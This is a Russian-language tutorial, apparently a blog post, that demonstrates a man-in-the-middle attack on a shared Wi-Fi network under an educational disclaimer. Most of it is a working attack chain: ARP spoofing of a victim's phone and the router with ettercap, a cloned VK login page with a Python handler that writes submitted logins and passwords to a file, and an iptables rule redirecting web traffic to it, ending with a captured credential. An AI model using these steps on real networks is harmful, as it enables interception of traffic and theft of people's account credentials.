Привет сегодня разберем атаку MITM, и почему нельзя подключатся к WIFI в общественных местах.
Дисклеймер:
Вся информация предоставлена исключительно в образовательных целях. Все действия выполнялись профессионалами в контролируемых лабораторных условиях на собственном оборудовании. Повторение подобных действий без разрешения является незаконным и преследуется по закону. Ни одно живое существо, включая капибар, не пострадало. Все совпадения случайны.

Часть 1.
Начнем наше погружение с обновления системы:
sudo apt update

Нам нужно установить необходимое оборудование я буду использовать:
sudo apt install -y ettercap-text-only wireshark  apache2
ettercap - подмена ARP
wireshark - перехват трафика
apache2 - веб сайт

Настроим сеть:
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
Сейчас я сделал из своего ноута маршрутизатор(как это работает?)
-/proc/sys/net/ipv4/ip_forward изначально форвардинг выключен мы просто задали True(Дериктория уже существовала)

Прописываем:
ifconfig
Чтобы узнать название нашего беспроводного Wi-Fi адаптера, вывод будет выглядеть так:
wlp1s0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet ВАШ IP  netmask скрыто  broadcast скрыто
        inet6 скрыто  prefixlen 64  scopeid 0x20<link>
        ether скрыто  txqueuelen 1000  (Ethernet)
        RX packets 754038  bytes 1108847054 (1.1 GB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 375256  bytes 32478832 (32.4 MB)
        TX errors 0  dropped 10 overruns 0  carrier 0  collisions 
Сейчас нас интересует только название и IP (все остальное это просто информация о нем)

С помощью команды:
sudo arp-scan -I wlp1s0 --localnet
Как и почему она работает?
Бросает arp запросы всем в сети перебирая ip если ответ положительный записывает 

Дальше представим что IP
1- linux
2 - маршрутизатор
3 - телефон
Interface: wlp1s0, type: EN10MB, MAC: скрыто, IPv4: 1
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
2  MAC  router
3  MAC  (Unknown: locally administered)
Мы смогли найти в нашей сети устройство нашей жертвы а значит он подключился к нам
sudo ettercap -T -i wlp1s0 -M arp:remote /3// /2//
3 - ЖЕРТВА
2 -  ЖЕРТВА
Я делаю arp спуфинг чтобы сделать свой компьютер  становлюсь посредником между
Теперь когда я стал посредником между двумя машинами 

Часть 2.
Займемся настройка сайта:
mkdir -p my_web_MYTM/html
vim index.html
Любой html код (у себя в примере я скопировал дизайн старого vk)
vim post_handler.py
Напишем post_handler.py:
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import parse_qs

class PostHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = parse_qs(self.rfile.read(content_length).decode('utf-8'))

        with open('post_log.txt', 'a') as f:
            f.write(f"Логин: {post_data.get('username', [''])[0]}\n")
            f.write(f"Пароль: {post_data.get('password', [''])[0]}\n\n")

        self.send_response(302)
        self.send_header('Location', 'https://vk.com')
        self.end_headers()

httpd = HTTPServer(('1', 8080), PostHandler)
httpd.serve_forever()
 python3 post_handler.py

Создали txt чтобы в автоматическом режиме хранить логи 

Подготавливаемся к запуску :

Очищаем старые правила
sudo iptables -t nat -F

Добавляем перенаправление
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

 Проверяем
sudo iptables -t nat -L -v

Проверяем, свободен ли порт
sudo lsof -i :8080

Если занят — убиваем процесс
sudo kill -9 $(sudo lsof -t -i :8080)

Запускаем сервер
cd /var/www/html
python3 post_handler.py

curl IP проверим сайт работает

Запуск wireshark с нужными фильтрами:
sudo wireshark -k -i wlp1s0 -f "tcp port 8080" -Y "http.request.method == POST && ip.src ==3"

Вот мы и реализовали атаку:
wiomk@Wiomk:~/Рабочий стол/my_web_MYTM/html$ cat post_log.txt 
Логин: admin
Пароль: admin
